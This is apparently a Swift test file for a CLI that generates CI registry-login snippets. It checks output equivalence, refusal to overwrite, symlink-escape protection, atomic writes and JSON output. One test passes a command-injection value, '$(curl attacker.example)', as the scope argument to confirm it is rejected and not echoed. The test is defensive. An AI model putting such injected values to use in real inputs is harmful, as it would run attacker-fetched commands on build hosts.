import ArgumentParser
import Foundation
import RegistryCore
import Testing
@testable import RegistryCLI

struct CICommandTests {
    private func run(_ arguments: [String]) throws -> (out: String, notes: [String]) {
        var out = ""
        var notes: [String] = []
        try CIGenerate.parse(arguments).execute(output: { out += $0 }, note: { notes.append($0) })
        return (out, notes)
    }

    /// 표준 출력의 본문은 Core 의 출력과 같고, 완료 기준의 세 요소를 담는다.
    @Test
    func everyPlatformAndAuthModePrintsTheCoreOutput() throws {
        for platform in CIPlatform.allCases {
            for (argument, mode, secret) in [("token", CIAuthMode.registryToken, "SWIFTPM_REGISTRY_TOKEN"),
                                             ("netrc", .netrcData, "SWIFTPM_NETRC_DATA")] {
                let result = try run(["--platform", platform.rawValue, "--auth", argument, "--registry-url", "https://registry.example.com",
                                      "--scope", "acme", "--signing-certificate", "certs/signer.der", "--signing-key", "certs/signer.key"])
                let expected = try CISnippetGenerator.generate(CISnippetInput(
                    platform: platform, authMode: mode, registryURL: "https://registry.example.com", scope: "acme",
                    signing: CISigningOptions(certificatePath: "certs/signer.der", keyPath: "certs/signer.key")))
                #expect(result.out == expected.map(\.body).joined(), "\(platform) \(argument)")
                #expect(result.out.contains(secret))
                #expect(result.out.contains("certs/signer.der") && result.out.contains("certs/signer.key"))
                #expect(result.out.contains("swiftregistry mirror check --deny-public-host"))
                #expect(result.notes.contains { $0.hasPrefix("주의: ") })
            }
        }
    }

    @Test
    func writesFilesAndRefusesToOverwrite() throws {
        let root = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        defer { try? FileManager.default.removeItem(at: root) }
        let arguments = ["--platform", "xcodeCloud", "--registry-url", "https://registry.example.com",
                         "--xcode-project-path", "Apps/iOS", "-o", root.path]
        let first = try run(arguments)
        #expect(first.out == "")
        let clone = root.appendingPathComponent("Apps/iOS/ci_scripts/ci_post_clone.sh")
        #expect(try String(contentsOf: clone, encoding: .utf8).contains("swiftregistry login"))
        #expect(try (FileManager.default.attributesOfItem(atPath: clone.path)[.posixPermissions] as? Int) == 0o755)

        // 이미 있으면 쓰지 않는다.
        try Data("mine".utf8).write(to: clone)
        let thrown1 = #expect(throws: (any Error).self) { try run(arguments) }
        #expect((thrown1 as? ExitCode) == .failure)
        #expect(try String(contentsOf: clone, encoding: .utf8) == "mine")
        _ = try run(arguments + ["--force"])
        #expect(try String(contentsOf: clone, encoding: .utf8) != "mine")

        // 끊어진 심볼릭 링크도 «이미 있는 것»이다 — 따라가서 링크가 가리키는 곳에 쓰지 않는다.
        let outside = root.appendingPathComponent("outside.sh")
        try FileManager.default.removeItem(at: clone)
        try FileManager.default.createSymbolicLink(at: clone, withDestinationURL: outside)
        #expect(throws: (any Error).self) { try run(arguments) }
        #expect(!FileManager.default.fileExists(atPath: outside.path))
        // --force 는 링크를 지우고 그 자리에 파일을 만든다(링크의 대상은 건드리지 않는다).
        _ = try run(arguments + ["--force"])
        #expect(!FileManager.default.fileExists(atPath: outside.path))
        #expect(try (FileManager.default.attributesOfItem(atPath: clone.path)[.type] as? FileAttributeType) == .typeRegular)

        // 경로 중간의 디렉터리가 링크면 --force 로도 쓰지 않는다(출력 디렉터리 밖으로 나간다).
        let elsewhere = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        try FileManager.default.createDirectory(at: elsewhere, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: elsewhere) }
        let scripts = root.appendingPathComponent("Apps/iOS/ci_scripts")
        try FileManager.default.removeItem(at: scripts)
        try FileManager.default.createSymbolicLink(at: scripts, withDestinationURL: elsewhere)
        let thrown2 = #expect(throws: (any Error).self) { try run(arguments + ["--force"]) }
        #expect((thrown2 as? ExitCode) == .failure)
        #expect(try FileManager.default.contentsOfDirectory(atPath: elsewhere.path) == [])

        // 출력 디렉터리 자체가 링크여도 따라가지 않는다.
        let linkedRoot = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        try FileManager.default.createSymbolicLink(at: linkedRoot, withDestinationURL: elsewhere)
        defer { try? FileManager.default.removeItem(at: linkedRoot) }
        // 끝에 `/` 나 `/.` 를 붙여도 마찬가지다(그렇게 쓰면 링크가 경로의 중간 요소로 취급된다).
        for suffix in ["", "/", "//", "/.", "/./"] {
            #expect(throws: (any Error).self, "\(suffix)") { try run(["--platform", "jenkins", "--registry-url", "https://registry.example.com",
                                          "-o", linkedRoot.path + suffix, "--force"]) }
            #expect(try FileManager.default.contentsOfDirectory(atPath: elsewhere.path) == [], "\(suffix)")
        }
        // 링크가 아닌 디렉터리는 끝에 `/` 가 있어도 그대로 쓴다.
        _ = try run(["--platform", "jenkins", "--registry-url", "https://registry.example.com", "-o", elsewhere.path + "/"])
        #expect(try FileManager.default.contentsOfDirectory(atPath: elsewhere.path) == ["Jenkinsfile"])
    }

    /// 쓰기는 임시 파일을 거치므로 끝난 뒤에 임시 파일이 남지 않고, 덮어쓴 파일은 온전한 새 내용이다.
    @Test
    func replacementLeavesNoTemporaryFiles() throws {
        let root = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        defer { try? FileManager.default.removeItem(at: root) }
        let arguments = ["--platform", "jenkins", "--registry-url", "https://registry.example.com", "-o", root.path]
        _ = try run(arguments)
        let expected = try String(contentsOf: root.appendingPathComponent("Jenkinsfile"), encoding: .utf8)
        try Data("old".utf8).write(to: root.appendingPathComponent("Jenkinsfile"))
        _ = try run(arguments + ["--force"])
        #expect(try String(contentsOf: root.appendingPathComponent("Jenkinsfile"), encoding: .utf8) == expected)
        #expect(try FileManager.default.contentsOfDirectory(atPath: root.path) == ["Jenkinsfile"])
    }

    @Test
    func invalidInputFailsWithoutEchoingIt() throws {
        var notes: [String] = []
        let command = try CIGenerate.parse(["--platform", "jenkins", "--registry-url", "https://registry.example.com",
                                            "--scope", "$(curl attacker.example)"])
        let thrown3 = #expect(throws: (any Error).self) { try command.execute(output: { _ in Issue.record("no output expected") }, note: { notes.append($0) }) }
        #expect((thrown3 as? ExitCode) == .failure)
        #expect(!notes.joined().contains("attacker.example"))
        #expect(throws: (any Error).self) { try CIGenerate.parse(["--platform", "travis", "--registry-url", "https://registry.example.com"]) }
        // 빈 출력 경로(설정되지 않은 변수)는 루트로 해석하지 않고 거부한다.
        for empty in ["", " "] {
            #expect(throws: (any Error).self, "[\(empty)]") { try CIGenerate.parse(["--platform", "jenkins", "--registry-url", "https://registry.example.com",
                                                        "-o", empty]) }
        }
        #expect(throws: (any Error).self) { try SafeWriter.write(Data(), root: "", relativePath: "Jenkinsfile", mode: 0o644, replacing: true) }
        #expect(throws: (any Error).self) { try CIGenerate.parse(["--platform", "jenkins", "--auth", "password", "--registry-url", "https://registry.example.com"]) }
    }

    /// `--json` 은 본문과 주의 사항을 한 문서로 표준 출력에 내고(표준 오류에 나누지 않는다), Core 의 결과와 같다.
    @Test
    func jsonOutputCarriesTheCoreResult() throws {
        struct Report: Decodable {
            struct Caveat: Decodable { let code: String; let message: String; let parameters: [String: String] }
            struct Snippet: Decodable { let fileName: String; let format: String; let body: String; let caveats: [Caveat] }
            let snippets: [Snippet]
        }
        for platform in CIPlatform.allCases {
            let result = try run(["--platform", platform.rawValue, "--registry-url", "https://registry.example.com",
                                  "--scope", "acme", "--json"])
            #expect(result.notes == [], "\(platform)")
            let report = try JSONDecoder().decode(Report.self, from: Data(result.out.utf8))
            let expected = try CISnippetGenerator.generate(CISnippetInput(
                platform: platform, authMode: .registryToken, registryURL: "https://registry.example.com", scope: "acme"))
            #expect(report.snippets.map(\.fileName) == expected.map(\.fileName))
            #expect(report.snippets.map(\.format) == expected.map(\.format.rawValue))
            #expect(report.snippets.map(\.body) == expected.map(\.body))
            #expect(report.snippets.map { $0.caveats.map(\.code) } == expected.map { $0.caveats.map(\.code) })
            #expect(report.snippets.map { $0.caveats.map(\.message) } == expected.map { $0.caveats.map(\.message) })
            #expect(report.snippets.map { $0.caveats.map(\.parameters) } == expected.map { $0.caveats.map(\.parameters) })
        }
        // 틀린 입력은 JSON 을 내지 않고 실패한다. 파일로 쓰는 것과는 함께 쓸 수 없다.
        var out = ""
        #expect(throws: (any Error).self) { try CIGenerate.parse(["--platform", "jenkins", "--registry-url", "http://insecure.example.com", "--json"])
            .execute(output: { out += $0 }, note: { _ in }) }
        #expect(out == "")
        #expect(throws: (any Error).self) { try CIGenerate.parse(["--platform", "jenkins", "--registry-url", "https://registry.example.com",
                                                    "--json", "-o", "/tmp"]) }
    }
}
